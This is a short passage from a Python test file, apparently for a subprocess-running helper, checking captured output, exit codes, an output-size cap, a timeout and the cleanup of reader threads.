        result = self.run("import sys\nsys.stdout.write('out' * 1000)\nsys.stderr.write('err')\nsys.exit(3)")
        assert (result.returncode, result.stdout, result.stderr, result.overflow) == (3, b'out' * 1000, b'err', None)
        assert reader_threads() == []

    def test_output_limit_and_deadline_still_stop_the_process(self):
        result = self.run("import sys\nwhile True: sys.stdout.buffer.write(b'x' * 65536)", max_stdout=100_000)
        assert result.overflow == 'stdout' and len(result.stdout) <= 100_000
        with pytest.raises(subprocess.TimeoutExpired):
            self.run("import time\ntime.sleep(60)", timeout=1)
        assert reader_threads() == []
